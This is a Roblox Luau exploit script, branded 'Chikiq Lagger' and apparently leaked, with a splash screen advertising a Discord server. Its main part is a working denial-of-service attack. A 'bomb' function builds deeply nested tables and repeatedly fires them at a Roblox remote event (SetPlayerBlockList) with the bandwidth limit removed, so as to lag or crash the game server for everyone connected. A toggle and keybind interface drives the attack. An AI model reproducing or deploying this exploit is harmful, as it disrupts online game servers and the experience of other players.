local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")

local LocalPlayer = Players.LocalPlayer

----------------------------------------------------------------
-- LOADING SCREEN SECTION
----------------------------------------------------------------
local function runLoadingScreen(onComplete)
    task.spawn(function()
        local playerGui = LocalPlayer:WaitForChild('PlayerGui')
        local screenGui = Instance.new('ScreenGui')

        screenGui.Name = 'Chikiq_Leaks'
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.DisplayOrder = 999999
        screenGui.Parent = playerGui

        local bg = Instance.new('Frame')
        bg.Size = UDim2.new(1, 0, 1, 0)
        bg.BackgroundColor3 = Color3.new(0, 0, 0)
        bg.BorderSizePixel = 0
        bg.BackgroundTransparency = 1
        bg.Parent = screenGui

        local leakText = Instance.new('TextLabel')
        leakText.Size = UDim2.new(1, 0, 0.4, 0)
        leakText.Position = UDim2.new(0, 0, 0.3, 0)
        leakText.BackgroundTransparency = 1
        leakText.Text = 'Leaked by fpsl'
        leakText.TextColor3 = Color3.new(1, 1, 1)
        leakText.TextScaled = true
        leakText.Font = Enum.Font.GothamBold
        leakText.TextTransparency = 1
        leakText.Parent = bg

        local discordText = Instance.new('TextLabel')
        discordText.Size = UDim2.new(1, 0, 0.4, 0)
        discordText.Position = UDim2.new(0, 0, 0.3, 0)
        discordText.BackgroundTransparency = 1
        discordText.Text = 'discord.gg/freesources'
        discordText.TextColor3 = Color3.new(1, 1, 1)
        discordText.TextScaled = true
        discordText.Font = Enum.Font.GothamBold
        discordText.TextTransparency = 1
        discordText.Parent = bg

        local skipBtn = Instance.new('TextButton')
        skipBtn.Size = UDim2.new(0.18, 0, 0.09, 0)
        skipBtn.Position = UDim2.new(0.41, 0, 0.78, 0)
        skipBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        skipBtn.Text = 'Skip'
        skipBtn.TextColor3 = Color3.new(1, 1, 1)
        skipBtn.TextScaled = true
        skipBtn.Font = Enum.Font.GothamSemibold
        skipBtn.BorderSizePixel = 0
        skipBtn.BackgroundTransparency = 1
        skipBtn.Visible = false
        skipBtn.Parent = bg

        local corner = Instance.new('UICorner')
        corner.CornerRadius = UDim.new(0, 12)
        corner.Parent = skipBtn

        local fadeIn = TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
        local fadeOut = TweenInfo.new(0.6, Enum.EasingStyle.Quad, Enum.EasingDirection.In)

        local function tween(obj, props, info)
            TweenService:Create(obj, info, props):Play()
        end

        tween(bg, {BackgroundTransparency = 0}, fadeIn)
        task.wait(0.4)
        tween(leakText, {TextTransparency = 0}, fadeIn)
        task.wait(1.5)
        tween(leakText, {TextTransparency = 1}, fadeOut)
        task.wait(0.6)
        tween(discordText, {TextTransparency = 0}, fadeIn)

        skipBtn.Visible = true
        tween(skipBtn, {BackgroundTransparency = 0, TextTransparency = 0}, fadeIn)

        local hasSkipped = false
        local function skipLeak()
            if hasSkipped then return end
            hasSkipped = true
            
            setclipboard('discord.gg/freesources')
            skipBtn.Text = 'join for more. and if someone is leaking report it for free access'

            task.wait(3.2)
            tween(bg, {BackgroundTransparency = 1}, fadeOut)
            tween(discordText, {TextTransparency = 1}, fadeOut)
            tween(skipBtn, {BackgroundTransparency = 1, TextTransparency = 1}, fadeOut)
            task.wait(1.1)
            screenGui:Destroy()
            
            if onComplete then onComplete() end
        end

        skipBtn.MouseButton1Click:Connect(skipLeak)
        UserInputService.InputBegan:Connect(function(input, gameProcessed)
            if gameProcessed then return end
            if (input.KeyCode == Enum.KeyCode.Escape or input.UserInputType == Enum.UserInputType.MouseButton2) and skipBtn.Visible then
                skipLeak()
            end
        end)
    end)
end

----------------------------------------------------------------
-- LAGGER LOGIC SECTION
----------------------------------------------------------------
local isMobile = UserInputService.TouchEnabled and not UserInputService.MouseEnabled
local LAGGER_CONFIG = isMobile and {TableIncrease = 290, Tries = 1, LoopWaitTime = 0.85} or {TableIncrease = 265, Tries = 1, LoopWaitTime = 0.05}
local CUSTOM_REMOTE_PATH = "RobloxReplicatedStorage.SetPlayerBlockList"
local CONFIG_FILE_NAME = "voidxhub-lagger.config"

-- Purple Color Helper
local function getPurpleSequence()
    return ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromRGB(120, 0, 255)),
        ColorSequenceKeypoint.new(0.5, Color3.fromRGB(60, 0, 150)),
        ColorSequenceKeypoint.new(1, Color3.fromRGB(120, 0, 255))
    })
end

local function loadConfig()
    local success, data = pcall(function() return readfile(CONFIG_FILE_NAME) end)
    if success and data then
        local decoded = HttpService:JSONDecode(data)
        if decoded and decoded.boundKey then return decoded.boundKey end
    end
    return nil
end

local function saveConfig(boundKey)
    local data = HttpService:JSONEncode({boundKey = boundKey})
    pcall(function() writefile(CONFIG_FILE_NAME, data) end)
end

local function resolveRemote(path)
    if not path or path == "" then return nil end
    local obj = game
    local cleaned = path:gsub("^game%.", "")
    for segment in cleaned:gmatch("[^%.]+") do
        if obj then obj = obj[segment] else return nil end
    end
    return obj
end

local function bomb(tableincrease, tries)
    local maintable = {}
    local spammedtable = {{}}
    local z = spammedtable[1]
    for i = 1, tableincrease do
        local tableins = {}
        table.insert(z, tableins)
        z = tableins
    end
    local maximum = (499999 / (tableincrease + 2)) or 9999999
    for i = 1, maximum do
        table.insert(maintable, spammedtable)
        if i % 5000 == 0 then task.wait() end
    end
    local remote = resolveRemote(CUSTOM_REMOTE_PATH)
    if remote then
        for i = 1, tries do
            pcall(function()
                if remote:IsA("RemoteEvent") or remote:IsA("UnreliableRemoteEvent") then
                    remote:FireServer(maintable)
                elseif remote:IsA("RemoteFunction") then
                    remote:InvokeServer(maintable)
                end
            end)
        end
    end
end

local laggerEnabled = false
local laggerThread = nil

local function startLaggerLoop()
    while laggerEnabled do
        game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
        task.spawn(function() bomb(LAGGER_CONFIG.TableIncrease, LAGGER_CONFIG.Tries) end)
        task.wait(math.max(LAGGER_CONFIG.LoopWaitTime, 0.15))
    end
end

local function stopLaggerLoop()
    laggerEnabled = false
    if laggerThread then coroutine.close(laggerThread); laggerThread = nil end
end

local function startLagger()
    if laggerThread then return end
    laggerEnabled = true
    laggerThread = coroutine.create(startLaggerLoop)
    coroutine.resume(laggerThread)
end

----------------------------------------------------------------
-- MAIN UI CONSTRUCT (VOIDxHub)
----------------------------------------------------------------
local function loadMainUI()
    local ScreenGui = Instance.new("ScreenGui")
    ScreenGui.Name = "VOIDxHubLagger"
    ScreenGui.ResetOnSpawn = false
    ScreenGui.Parent = CoreGui

    local Frame = Instance.new("Frame")
    Frame.BackgroundTransparency = 0.15
    Frame.Position = UDim2.new(0, 30, 0, 137)
    Frame.ClipsDescendants = true
    Frame.Active = true
    Frame.BackgroundColor3 = Color3.fromRGB(10, 5, 15) -- Darker purple tint
    Frame.Size = UDim2.new(0, 200, 0, 130)
    Frame.Parent = ScreenGui

    local UICorner = Instance.new("UICorner")
    UICorner.CornerRadius = UDim.new(0, 10)
    UICorner.Parent = Frame

    local UIStroke = Instance.new("UIStroke")
    UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    UIStroke.Thickness = 2.5
    UIStroke.Color = Color3.new(1, 1, 1)
    UIStroke.Parent = Frame

    local Gradient = Instance.new("UIGradient")
    Gradient.Color = getPurpleSequence()
    Gradient.Parent = UIStroke

    task.spawn(function()
        while task.wait() do Gradient.Rotation = (Gradient.Rotation + 1.5) % 360 end
    end)

    local TitleLabel = Instance.new("TextLabel")
    TitleLabel.Font = Enum.Font.GothamBlack
    TitleLabel.BackgroundTransparency = 1
    TitleLabel.Position = UDim2.new(0, 10, 0, 5)
    TitleLabel.TextColor3 = Color3.new(1, 1, 1)
    TitleLabel.Text = "Chikiq Lagger"
    TitleLabel.TextSize = 16
    TitleLabel.Size = UDim2.new(1, -40, 0, 20)
    TitleLabel.TextXAlignment = Enum.TextXAlignment.Left
    TitleLabel.Parent = Frame

    local TitleGrad = Instance.new("UIGradient")
    TitleGrad.Color = getPurpleSequence()
    TitleGrad.Parent = TitleLabel
    task.spawn(function()
        while task.wait() do TitleGrad.Rotation = (TitleGrad.Rotation + 2) % 360 end
    end)

    local MinimizeBtn = Instance.new("TextButton")
    MinimizeBtn.Font = Enum.Font.GothamBlack
    MinimizeBtn.BackgroundColor3 = Color3.fromRGB(20, 10, 30)
    MinimizeBtn.Position = UDim2.new(1, -32, 0, 8)
    MinimizeBtn.TextColor3 = Color3.fromRGB(180, 100, 255)
    MinimizeBtn.Text = "-"
    MinimizeBtn.Size = UDim2.new(0, 24, 0, 24)
    MinimizeBtn.Parent = Frame
    Instance.new("UICorner", MinimizeBtn).CornerRadius = UDim.new(0, 6)

    local function createRow(name, pos, parent)
        local row = Instance.new("Frame")
        row.Position = pos
        row.BackgroundColor3 = Color3.fromRGB(20, 15, 25)
        row.Size = UDim2.new(1, -20, 0, 34)
        row.Parent = parent
        Instance.new("UICorner", row)
        local s = Instance.new("UIStroke", row)
        s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
        s.Thickness = 1
        local g = Instance.new("UIGradient", s)
        g.Color = getPurpleSequence()
        task.spawn(function() while task.wait() do g.Rotation = (g.Rotation + 1) % 360 end end)
        return row
    end

    local ToggleRow = createRow("Toggle", UDim2.new(0, 10, 0, 48), Frame)
    local ToggleLabel = Instance.new("TextLabel")
    ToggleLabel.BackgroundTransparency = 1
    ToggleLabel.TextColor3 = Color3.new(1, 1, 1)
    ToggleLabel.Font = Enum.Font.GothamBlack
    ToggleLabel.Text = "Enable Lagger"
    ToggleLabel.Size = UDim2.new(1, 0, 1, 0)
    ToggleLabel.Position = UDim2.new(0, 10, 0, 0)
    ToggleLabel.TextXAlignment = Enum.TextXAlignment.Left
    ToggleLabel.Parent = ToggleRow

    local SwitchBg = Instance.new("Frame")
    SwitchBg.Size = UDim2.new(0, 36, 0, 18)
    SwitchBg.Position = UDim2.new(1, -46, 0.5, -9)
    SwitchBg.BackgroundColor3 = Color3.fromRGB(30, 20, 40)
    SwitchBg.Parent = ToggleRow
    Instance.new("UICorner", SwitchBg).CornerRadius = UDim.new(0, 9)

    local SwitchKnob = Instance.new("Frame")
    SwitchKnob.Size = UDim2.new(0, 14, 0, 14)
    SwitchKnob.Position = UDim2.new(0, 2, 0.5, -7)
    SwitchKnob.BackgroundColor3 = Color3.fromRGB(180, 100, 255)
    SwitchKnob.Parent = SwitchBg
    Instance.new("UICorner", SwitchKnob).CornerRadius = UDim.new(0, 7)

    local ToggleBtn = Instance.new("TextButton")
    ToggleBtn.Size = UDim2.new(1,0,1,0)
    ToggleBtn.BackgroundTransparency = 1
    ToggleBtn.Text = ""
    ToggleBtn.Parent = ToggleRow

    local KeybindRow = createRow("Keybind", UDim2.new(0, 10, 0, 88), Frame)
    local KeyLabel = Instance.new("TextLabel")
    KeyLabel.BackgroundTransparency = 1
    KeyLabel.TextColor3 = Color3.new(1, 1, 1)
    KeyLabel.Font = Enum.Font.GothamBlack
    KeyLabel.Text = "Keybind"
    KeyLabel.Size = UDim2.new(1, 0, 1, 0)
    KeyLabel.Position = UDim2.new(0, 10, 0, 0)
    KeyLabel.TextXAlignment = Enum.TextXAlignment.Left
    KeyLabel.Parent = KeybindRow

    local KeyBtn = Instance.new("TextButton")
    KeyBtn.Size = UDim2.new(0, 60, 0, 22)
    KeyBtn.Position = UDim2.new(1, -68, 0.5, -11)
    KeyBtn.BackgroundColor3 = Color3.fromRGB(40, 30, 50)
    KeyBtn.TextColor3 = Color3.fromRGB(200, 150, 255)
    KeyBtn.Font = Enum.Font.GothamBlack
    KeyBtn.TextSize = 10
    KeyBtn.Text = "[ -- ]"
    KeyBtn.Parent = KeybindRow
    Instance.new("UICorner", KeyBtn).CornerRadius = UDim.new(0, 5)

    -- Interaction Logic
    local minimized = false
    MinimizeBtn.MouseButton1Click:Connect(function()
        minimized = not minimized
        TweenService:Create(Frame, TweenInfo.new(0.35, Enum.EasingStyle.Quint), {Size = minimized and UDim2.new(0, 200, 0, 40) or UDim2.new(0, 200, 0, 130)}):Play()
        MinimizeBtn.Text = minimized and "+" or "-"
    end)

    local function setToggle(state)
        laggerEnabled = state
        TweenService:Create(SwitchKnob, TweenInfo.new(0.15), {Position = state and UDim2.new(1, -16, 0.5, -7) or UDim2.new(0, 2, 0.5, -7)}):Play()
        TweenService:Create(SwitchBg, TweenInfo.new(0.15), {BackgroundColor3 = state and Color3.fromRGB(80, 40, 120) or Color3.fromRGB(30, 20, 40)}):Play()
        if state then startLagger() else stopLaggerLoop() end
    end

    ToggleBtn.MouseButton1Click:Connect(function() setToggle(not laggerEnabled) end)

    local boundKey = nil
    local listening = false
    local saved = loadConfig()
    if saved then boundKey = saved; KeyBtn.Text = "[ " .. tostring(saved):sub(14) .. " ]" end

    KeyBtn.MouseButton1Click:Connect(function() listening = true; KeyBtn.Text = "[ ... ]" end)

    UserInputService.InputBegan:Connect(function(input, gpe)
        if gpe then return end
        if listening then
            if input.UserInputType == Enum.UserInputType.Keyboard then
                boundKey = input.KeyCode
                KeyBtn.Text = "[ " .. tostring(input.KeyCode):sub(14) .. " ]"
                listening = false
                saveConfig(boundKey)
            end
        elseif boundKey and input.KeyCode == boundKey then
            setToggle(not laggerEnabled)
        end
    end)

    -- Basic Dragging
    local dragging, dragStart, startPos
    Frame.InputBegan:Connect(function(input)
        if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) and not minimized then
            dragging = true; dragStart = input.Position; startPos = Frame.Position
        end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
            local delta = input.Position - dragStart
            Frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
    UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then dragging = false end
    end)
end

----------------------------------------------------------------
-- EXECUTION START
----------------------------------------------------------------
for _, v in pairs(workspace:GetDescendants()) do
    if v:IsA("Texture") or v:IsA("Decal") then v:Destroy()
    elseif v:IsA("Part") and v.Material ~= Enum.Material.Neon and v.Material ~= Enum.Material.ForceField then
        v.Material = Enum.Material.SmoothPlastic
    end
end

runLoadingScreen(loadMainUI)
